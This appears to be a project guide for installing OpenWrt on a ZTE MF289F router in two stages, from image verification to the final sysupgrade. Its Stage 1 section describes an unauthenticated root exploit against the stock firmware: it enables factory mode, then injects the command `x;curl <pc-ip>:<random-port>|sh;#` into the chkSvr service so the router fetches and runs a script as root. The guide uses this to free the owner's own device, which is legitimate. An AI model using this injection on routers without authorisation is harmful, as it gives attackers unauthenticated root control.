# 02: Image Preparation & Two-Stage OpenWrt Installation

The [mf289f-flasher](../flasher/README.md) Web UI and CLI wizard automate this procedure. The manual steps below use the standalone MF289F scripts.

We used the original scripts to install 24.10.8 on an MF289F Ver.A(T2) with Vodafone DE B08. The examples below use `zte_mf289f` and rootfs on mtd17. The experimental MF286D profile has a different image identity and rootfs on mtd9. A user [reported a successful install on Nordic B14](https://github.com/synistr/zte-mf289f-openwrt/issues/1#issuecomment-7711742005) and a separate modem issue.

## 1. Choosing the OpenWrt version

- OpenWrt 25.12.6 on Linux 6.12 with apk is the default in mf289f-flasher. Our MF289F Ver.A(T2) later ran this version. For custom builds, mf289f-flasher verifies `profiles.json` against OpenWrt's published SHA-256, uses additive mode (`diff_packages=false`), then checks the image for all default, device and requested packages. It also enables both wifi-device and wifi-iface in first-boot Wi-Fi defaults.
- OpenWrt 24.10.8 build r29233-443ec4032a on Linux 6.6.144 with opkg: verified conservative fallback on Ver.A(T2) with kmod-ath10k-ct, ath10k-firmware-qca4019-ct, native board-2.bin calibration for both 2.4 GHz at `bmi-board-id=20` and 5 GHz at `bmi-board-id=21`, and Snapdragon X24 QMI, MBIM, and NCM support on USB ID 19d2:1432. Earlier 25.12.x builds had upstream ath10k_ahb reports on ipq40xx in OpenWrt GitHub issues #22793 and #27032, so 24.10.8 remains selectable in mf289f-flasher if you prefer Linux 6.6.

## 2. Prepare both OpenWrt images

You need two verified images on your PC before touching the router.

### A. Stage 1 image: official unmodified initramfs

Download the official unmodified release image from [downloads.openwrt.org](https://downloads.openwrt.org/releases/25.12.6/targets/ipq40xx/generic/) (or the [24.10.8 fallback directory](https://downloads.openwrt.org/releases/24.10.8/targets/ipq40xx/generic/)):

- openwrt-25.12.6-ipq40xx-generic-zte_mf289f-initramfs-zImage.itb (or the 24.10.8 equivalent)

Verify its SHA-256 against upstream sha256sums, then check U-Boot 2012.07 compatibility locally. Both [scripts/verify_initramfs.sh](../scripts/verify_initramfs.sh) and `mf289f-flasher verify-initramfs` bind the default configuration to the MF289F kernel/device tree, recompute its hashes, and reject unsupported hash algorithms or any external FIT ramdisk-1 overlay. The standalone shell verifier requires `u-boot-tools` and `device-tree-compiler`:

```bash
./scripts/verify_initramfs.sh openwrt-25.12.6-ipq40xx-generic-zte_mf289f-initramfs-zImage.itb
```

> [!IMPORTANT]
> Do not patch a custom FIT ramdisk-1 into initramfs-zImage.itb to pre-enable Wi-Fi in Stage 1. DE B08 U-Boot 2012.07's `ft_board_setup()` stack overwrites the tail bytes of small appended ramdisk-1 overlays, as detailed in [04-pitfalls-and-lessons-learned.md](04-pitfalls-and-lessons-learned.md). Use the unmodified official initramfs-zImage.itb and connect over the Ethernet LAN port for Stage 2, or compile a dedicated Buildroot initramfs without ramdisk-1.

If your PC has no Ethernet port for Stage 2, you can build an optional temporary Wi-Fi setup initramfs from official OpenWrt sources via [.github/workflows/build-wifi-initramfs.yml](../.github/workflows/build-wifi-initramfs.yml) and [scripts/prepare_initramfs_wifi_files.sh](../scripts/prepare_initramfs_wifi_files.sh). Because the setup scripts are compiled directly into the kernel's embedded initramfs rather than appended as FIT ramdisk-1, the resulting .itb passes strict verification and can be selected directly in Web UI Step 1A or via `./mf289f-flasher wizard --initramfs <path-to-itb>`.

### B. Stage 2 image: custom squashfs-sysupgrade.bin

Use the [OpenWrt Firmware Selector](https://firmware-selector.openwrt.org/?version=25.12.6&target=ipq40xx%2Fgeneric&id=zte_mf289f) (or [24.10.8](https://firmware-selector.openwrt.org/?version=24.10.8&target=ipq40xx%2Fgeneric&id=zte_mf289f)) or [mf289f-flasher](../flasher/README.md) to build a custom squashfs-sysupgrade.bin with:

1. Packages:
   - For **OpenWrt 25.12.6** (default, apk): keep the pre-populated default MF289F packages in Customize installed packages and append [templates/openwrt-25.12-addon-packages.txt](../templates/openwrt-25.12-addon-packages.txt). Do not paste the older 24.10.8 opkg list onto 25.12.
     If the Firmware Selector reports [`missing (openwrt:section)`](https://github.com/openwrt/asu/issues/1684) as the only package error, replace just `libustream-mbedtls` with `libustream-mbedtls20201210` and retry. Leave the other packages in place.
   - For **OpenWrt 24.10.8** (fallback, opkg): paste the complete profile from [templates/openwrt-24.10.8-packages.txt](../templates/openwrt-24.10.8-packages.txt).
   Both profiles add LuCI SSL, owut, QMI/MBIM/NCM modem protocols, sms-tool, ubi-utils, Watchcat, picocom, usbutils, curl, and nano, leaving plenty of headroom inside the 29 MiB mtd17 partition.
2. First-boot script from [templates/99-asu-defaults.sh](../templates/99-asu-defaults.sh):
   - Replace "CHANGE-ME-STRONG-WPA2-KEY", country code, timezone, and SSIDs before building.
   - Prevents the ipq40xx first-boot Wi-Fi race where ath10k probes via `/etc/hotplug.d/ieee80211/10-wifi-detect` after uci-defaults finishes. The locked helper `/usr/sbin/mf289f-apply-wifi-defaults` runs from uci-defaults, hotplug 20-mf289f-wifi-defaults, and `/etc/rc.local`, and only modifies untouched default AP sections where `ssid='OpenWrt'` and `disabled='1'`.

Verify the custom image offline with Python 3.9 or newer, `u-boot-tools`, `device-tree-compiler`, `squashfs-tools` and a POSIX shell. Pass the version selected in the Firmware Selector and the path to one image.

```bash
python3 ./scripts/verify_sysupgrade.py --custom 25.12.6 /path/to/your-sysupgrade.bin
```

For the fallback build, use `--custom 24.10.8`. The custom check requires the selected release, the documented MF289F package set and a first-boot script with valid shell syntax and no active placeholder key. If you added more packages, pass `--require-package NAME` for each one. Use `--defaults PATH` to compare the embedded script byte for byte with the file you submitted.

For an official image, omit `--custom`. The base check verifies the board, the selected FIT payloads, the available space and the required system packages and files. It accepts images without a custom first-boot script. To verify the download, pass `--sha256 HEX` with the expected digest from the release or build.

The Go ASU workflow gets the current package lists from OpenWrt’s checksum-verified profile for that release and compares the embedded defaults with the requested script. The Python verifier works offline with the documented package sets for these two releases.

### What the checks cover

- `BOARD=zte_mf289f`, default configuration `config@ap.dk04.1-c1` and load and entry addresses `0x80208000`
- Kernel and MF289F device-tree hashes calculated over the selected data. The bootloader accepts CRC32, SHA-1 and MD5. The official images use CRC32 and SHA-1.
- A readable SquashFS with the required boot, LAN, SSH, Wi-Fi, modem and upgrade packages and files
- At least 10 MiB of space in mtd17 beyond the kernel and root filesystem sizes
- In custom mode, the release, profile packages, all 22 documented additions and the `99-asu-defaults` script

## 3. Why a two-stage installation is required

Direct single-stage flashing from stock Linux 3.14.77 hits two hard constraints:

1. Stock Linux 3.14.77 gluebi locks ubi_rootfs with "EBUSY": even after pivot_root into tmpfs and a clean non-lazy `umount /mnt`, stock gluebi retains an exclusive kernel reference on ubi_rootfs, so `ubirmvol /dev/ubi0 -N ubi_rootfs` fails with "Device or resource busy".
2. OpenWrt requires volume 1 to be named "rootfs", not "ubi_rootfs": OpenWrt's DTS passes `root=/dev/ubiblock0_1` and its ubiblock auto-attach logic specifically looks for "rootfs".

Booting OpenWrt initramfs in Stage 1 avoids gluebi completely so OpenWrt's own ubirmvol and `sysupgrade -n` can perform the clean NAND flash in Stage 2.

## 4. Stage 1: boot OpenWrt initramfs via ubi0_0

For serial recovery or stock firmwares that lack the `CHANGE_MODE` / `chkSvr` path (or fail the exact MTD/stock-FIT checks), use the standard 3.3 V UART and TFTP procedure at [openwrt.org/toh/zte/mf289f](https://openwrt.org/toh/zte/mf289f).

### Prerequisites

- A PC connected to the stock router over LAN or Wi-Fi. The Go app opens root access automatically; an already open root shell is only an advanced alternative.
- Completed, verified mtd0 to mtd19 backup with raw FIT magic 0xd00dfeed at offset 0x00 of the stock kernel; see [01-hardware-mtd-and-backup.md](01-hardware-mtd-and-backup.md).
- Locally verified openwrt-25.12.6-ipq40xx-generic-zte_mf289f-initramfs-zImage.itb (or 24.10.8 fallback).

### Automatic stock root access (factory mode + chkSvr)

Both `mf289f-flasher` and [scripts/mf289f_root.py](../scripts/mf289f_root.py) implement the two-step unauthenticated local root path discovered in stock ZTE MF289F userland (analyzed offline in Vodafone IT B01 and live-verified on Vodafone DE B08):

1. **Auto-enabling factory mode (`CHANGE_MODE`):** `chkSvr` only listens on TCP 3535 while factory mode (`fac_mode=1`) is active. If TCP 3535 is closed because the router is in normal mode (`fac_mode=0`), the tool reads `wa_inner_version`, `cr_version`, and `RD` from `/goform/goform_get_cmd_process`, computes `AD = md5(md5(wa_inner_version + cr_version) + RD)`, and posts `isTest=false&goformId=CHANGE_MODE&change_mode=1&AD=<AD>` to `/goform/goform_set_cmd_process`. On the MF289F, this runs `mode_change 1` and starts `chkSvr` inside the running OS without rebooting; the tool then waits up to 6 seconds for TCP 3535 to open.
2. **Non-blocking version read (`0xe6`):** A read-only `0xe6` request to TCP 3535 reads `cr_version`. Vodafone DE `CR_VDFDEMF289FV1.0.0B08` and Nordic `Nordic_MF286D_B14` are recognized reference versions. Other builds trigger a warning. A known model conflict stops installation. The MTD, UBI and stock FIT checks still apply.
3. The 0xd1 handler inserts its message unfiltered into `dd if=/dev/mtd6 of=/var/dump.bin bs=<message> count=1`. The payload starts with invalid `bs=x`, so dd aborts before opening flash or creating a dump file.
4. The actual payload is `x;curl <pc-ip>:<random-port>|sh;#`. The semicolon runs curl after the failed dd, and `#` comments out the appended `count=1`. Requests are exactly 2049 bytes and responses exactly 1025 bytes. The implementation checks the response opcode, status, and the 80-byte command-buffer limit.
5. The downloaded temporary script runs the requested command as root and returns combined output with a random exit-status trailer over a short-lived HTTP listener. Binary size, MD5, and SHA-256 are checked. The listener closes afterward, and nothing is installed persistently on the router.

For Stage 1, the same root transport invokes the normal relay wrapper. It downloads the verified script and image into /tmp, checks both MD5 values again, and runs the flash script with output redirected to a local RAM log. If the outer connection drops, the flasher waits for the separate completion report. Without a verified result, keep power connected and check the router state before proceeding.

### Steps for updating only ubi0_0 with RAM rollback

1. Compute the expected MD5 of your verified initramfs image on your PC:
   ```bash
   md5sum openwrt-25.12.6-ipq40xx-generic-zte_mf289f-initramfs-zImage.itb
   ```
2. Transfer [scripts/router_stage1_initramfs.sh](../scripts/router_stage1_initramfs.sh) and your verified initramfs image into `/tmp` on the router. Because stock MF289F firmware has no SSH server and [scripts/mf289f_root.py](../scripts/mf289f_root.py) executes commands rather than pushing files directly, serve both files briefly over HTTP from your PC and pull them with `curl` on the router:
   ```bash
   # In Terminal 1 on your PC (from a folder containing router_stage1_initramfs.sh and the .itb file):
   python3 -m http.server 8000 --bind <PC_LAN_IP>
   ```
   ```bash
   # In Terminal 2 on your PC (replace <PC_LAN_IP> with e.g. 192.168.0.2 and adjust the .itb filename):
   ./scripts/mf289f_root.py \
     'curl -fsSL http://<PC_LAN_IP>:8000/router_stage1_initramfs.sh -o /tmp/router_stage1_initramfs.sh && \
      curl -fsSL http://<PC_LAN_IP>:8000/openwrt-25.12.6-ipq40xx-generic-zte_mf289f-initramfs-zImage.itb -o /tmp/openwrt-initramfs.itb && \
      chmod 755 /tmp/router_stage1_initramfs.sh && \
      md5sum /tmp/router_stage1_initramfs.sh /tmp/openwrt-initramfs.itb'
   ```
   Verify both MD5 digests match your PC, then press `Ctrl+C` in Terminal 1 to stop the temporary HTTP server.
3. Run the read-only preflight on the router first:
   ```bash
   # Via mf289f_root.py (or run the inner `sh ...` command directly in an open root shell):
   ./scripts/mf289f_root.py \
     'sh /tmp/router_stage1_initramfs.sh --profile mf289f --preflight --md5 <EXPECTED_MD5> /tmp/openwrt-initramfs.itb'
   ```
   Confirm "PREFLIGHT_OK" before continuing. It checks that mtd9 is "0:ART", mtd10 is "mac", mtd17 is "rootfs" with size 0x01d00000, ubi0 contains exactly `kernel` and `ubi_rootfs`, `bad_peb_count` is readable (if > 0, it prints a warning while still allowing you to continue as long as free UBI LEBs are sufficient), mtdblock20 is idle, and free UBI LEBs, free /tmp RAM, FIT magic 0xd00dfeed, and exact file MD5 all pass.
4. Execute Stage 1 to write only ubi0_0 while leaving ubi0_1 and all other MTDs untouched. Redirect output to a local `/tmp` log first so a transient network drop cannot send SIGPIPE to `ubiupdatevol` or the rollback handler:
   ```bash
   # Via mf289f_root.py (SIGPIPE-safe local RAM log):
   ./scripts/mf289f_root.py --timeout 300 \
     'sh /tmp/router_stage1_initramfs.sh --profile mf289f --execute --md5 <EXPECTED_MD5> /tmp/openwrt-initramfs.itb > /tmp/stage1.log 2>&1; rc=$?; cat /tmp/stage1.log; exit $rc'
   ```
   The script backs up stock ubi0_0 into `/tmp/stock_kernel_backup.bin`, resizes ubi0_0 to fit initramfs at roughly 60 LEBs, writes via ubiupdatevol with up to 3 attempts, and verifies `upd_marker=0`, `corrupted=0`, exact read-back MD5, unchanged `ubi_rootfs`, and final sync. If resizing fails or the write cannot be verified, the script attempts rollback. It restores the original kernel allocation before writing the saved bytes. Check the rollback result before doing anything else.

   When using the Web UI, each execution consumes its preflight. The RAM backup blocks another attempt in the same boot (exit 35). Keep it intact. Only a verified rollback (exit 31 with the complete confirmation) allows a clean return to stock for another attempt. Resolve the cause first, then boot stock and repeat the preflight. If the result is incomplete or contradictory, keep power connected and inspect the state before doing anything else.
5. Only after seeing "STAGE1_VERIFIED_OK", reboot manually:
   ```bash
   # Via mf289f_root.py (or run `sync && reboot` directly in an open root shell):
   ./scripts/mf289f_root.py 'sync && { (sleep 1; reboot) </dev/null >/dev/null 2>&1 & } && echo REBOOT_SCHEDULED'
   ```

Allow several minutes for the router to become reachable after reboot. Power and Network LEDs will stay solid while the Wi-Fi LED stays off. That is normal for official initramfs.

## 5. Stage 2: permanent OpenWrt flash over LAN Ethernet

[Flasher Step 4](../flasher/README.md) automates these checks. If you are installing manually, stop at the first failed check. Removing the stock filesystem is irreversible without a backup. Keep the router powered and running initramfs if you need to retry.

1. Connect your PC directly to the MF289F LAN Ethernet port, not the WAN port. Your PC gets a 192.168.1.x IP via DHCP, or you can set static 192.168.1.50/24. If 192.168.1.1 does not respond, move the cable to the other Ethernet port on the back of the router. If you flashed the optional Buildroot Wi-Fi setup initramfs, connect to its temporary setup SSID instead to reach the same 192.168.1.1 address.
2. Connect over SSH with no password initially:
   ```bash
   ssh root@192.168.1.1
   ```
3. Run a quick read-only hardware check:
   ```sh
   uname -a
   cat /etc/openwrt_release
   cat /tmp/sysinfo/board_name /proc/mounts /proc/mtd
   cat /sys/class/ubi/ubi0/mtd_num
   dmesg | grep -E 'ath10k|qmi_wwan|19d2'
   ls -l /dev/cdc-wdm0 /dev/ttyUSB*
   ubinfo -a
   ```
4. Confirm the board is `zte,mf289f`, the root filesystem is in RAM and there is no `/overlay` or `/rom` mount. From your PC, upload the verified image to the router.
   ```bash
   scp -O openwrt-25.12.6-*-ipq40xx-generic-zte_mf289f-squashfs-sysupgrade.bin \
     root@192.168.1.1:/tmp/openwrt-sysupgrade.bin
   ```
5. Verify the MD5 on the router matches your PC before flashing:
   ```sh
   md5sum /tmp/openwrt-sysupgrade.bin
   ```
6. Confirm that `ubi0` is on `mtd17` and contains only healthy `ubi0_0` (`kernel`) and `ubi0_1` (`ubi_rootfs`). Stop if you see any other volume, including `ubi_rootfs_data`. For a retry after successful removal, expect only `kernel`. Check that free space plus the volumes to be replaced covers the kernel and root filesystem, each rounded up to 126,976-byte blocks, plus 16 blocks for the overlay.
7. Run OpenWrt's image checks in the SSH session. Continue only if this prints `Image checks passed`. The full platform test rejects the stock volume even for a valid image.
   ```sh
   (
     . /lib/functions.sh
     . /lib/functions/system.sh
     . /usr/share/libubox/jshn.sh
     include /lib/upgrade
     export VERBOSE=1 SAVE_CONFIG=0 IGNORE_MINOR_COMPAT=0 FORCE=0 REQUIRE_IMAGE_METADATA=1
     image=/tmp/openwrt-sysupgrade.bin
     command -v sysupgrade >/dev/null &&
       [ -x /usr/libexec/validate_firmware_image ] &&
       type platform_check_image >/dev/null &&
       [ "$(board_name)" = "zte,mf289f" ] &&
       fwtool_check_signature "$image" &&
       fwtool_check_image "$image" &&
       echo "Image checks passed"
   )
   ```
8. Only if the verified stock volume is present, remove it with `ubirmvol /dev/ubi0 -N ubi_rootfs`. Run `ubinfo -a` again. Confirm only `kernel` remains and that free blocks plus the reusable kernel blocks meet the same space requirement.
9. Test and install with matching clean-install options. The second command runs only if the first succeeds. On failure, read the diagnostic and correct the problem before retrying Stage 2. Never force the upgrade.
   ```sh
   sysupgrade -T -n /tmp/openwrt-sysupgrade.bin &&
     sysupgrade -n /tmp/openwrt-sysupgrade.bin
   ```

   On OpenWrt (both 24.10 and 25.12), a successful handoff to procd can print `Commencing upgrade. Closing all shell sessions.` and then return an ubus connection failure (often exit 10 or 246) or a signal termination (`SIGTERM`/`SIGKILL`, exit 143/137) because procd replaces itself with the upgrade process and closes running shells before replying. Once the exact handoff marker appears after a successful `sysupgrade -T`, treat that as installation in progress, not as a synchronous failure or a reason to interrupt power.

> [!CAUTION]
> Do not unplug power while sysupgrade is running. Without a 3.3 V UART adapter, interrupting NAND flashing will leave the router unbootable. Allow several minutes for the automatic reboot and SSH startup. A timeout leaves the installation status unconfirmed. Keep power connected and verify the running system before considering another attempt.

## 6. Verify permanent installation

After reboot, about 90 seconds later, connect via LAN or your configured Wi-Fi SSIDs and verify:

```sh
ssh root@192.168.1.1
ubinfo -a            # ubi0_0=kernel, ubi0_1=rootfs, ubi0_2=rootfs_data (check bad_peb_count)
df -h /overlay       # ~12 to 13 MiB free on UBIFS /overlay
wifi status          # radio0 (2.4 GHz) up: true, radio1 (5 GHz) up: true
ls -l /dev/cdc-wdm0  # Snapdragon X24 QMI control device present
```

Next step: [03-wifi-lte-and-post-install.md](03-wifi-lte-and-post-install.md).
